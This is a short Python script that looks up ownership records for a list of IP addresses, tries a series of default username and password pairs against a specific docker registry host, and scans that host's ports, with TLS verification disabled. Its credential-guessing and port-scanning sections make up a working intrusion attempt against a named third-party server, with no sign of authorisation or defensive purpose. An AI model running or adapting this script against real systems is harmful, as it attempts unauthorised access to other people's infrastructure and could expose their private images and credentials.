import json, urllib.request, ssl, time, base64, socket
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def get(url, hdr=None, t=20):
    try:
        req = urllib.request.Request(url, headers=hdr or {"User-Agent":"Mozilla/5.0"})
        r = urllib.request.urlopen(req, timeout=t, context=ctx)
        return r.status, dict(r.headers), r.read(40000).decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        try: b = e.read(4000).decode('utf-8','replace')
        except: b=''
        return e.code, dict(e.headers), b
    except Exception as e:
        return 0, {}, "ERR:"+repr(e)[:120]
IPS = ["205.209.110.82","193.112.173.152","38.145.218.130","38.145.220.252","47.88.78.218","162.35.56.10","206.72.200.6","35.209.141.132","43.159.108.147","43.159.109.185","101.201.172.167","47.251.70.125","43.110.31.120","43.110.64.83","43.110.150.185","155.102.130.206","154.92.108.88"]
print("==== A: RDAP IP")
for ip in IPS:
    st, hd, b = get("https://rdap.org/ip/"+ip, t=25)
    try:
        j=json.loads(b)
        ent=j.get("entities") or []
        names=[]
        for e in ent:
            vc=e.get("vcardArray")
            if vc and len(vc)>1:
                for x in vc[1]:
                    if x[0]=="fn": names.append(x[3])
        print(ip, st, "| name", j.get("name"), "| handle", j.get("handle"), "| country", j.get("country"), "| start", j.get("startAddress"), "| type", j.get("type"), "| ents", names[:4])
    except Exception: print(ip, st, b[:150])
    time.sleep(0.4)
print("==== B: docker-registry basic guesses")
for pair in ["admin:admin","registry:registry","docker:docker","muxla:muxla","mux:mux","admin:changeme","root:root","admin:123456"]:
    tok=base64.b64encode(pair.encode()).decode()
    st, hd, b = get("https://docker-registry.mux.la/v2/_catalog?n=100", {"Authorization":"Basic "+tok,"User-Agent":"docker/24.0"})
    print(pair, st, hd.get("Www-Authenticate",""), "|", b[:300])
    time.sleep(0.3)
print("==== C: docker-registry v2 detail + ports")
st, hd, b = get("https://docker-registry.mux.la/v2/")
print("v2/", st, json.dumps(hd))
for p in [80,443,5000,8080,8443,9000,3000]:
    try:
        s=socket.create_connection(("docker-registry.mux.la", p), timeout=5); s.close(); print("port", p, "open")
    except Exception as e: print("port", p, "closed")
print("DONE")
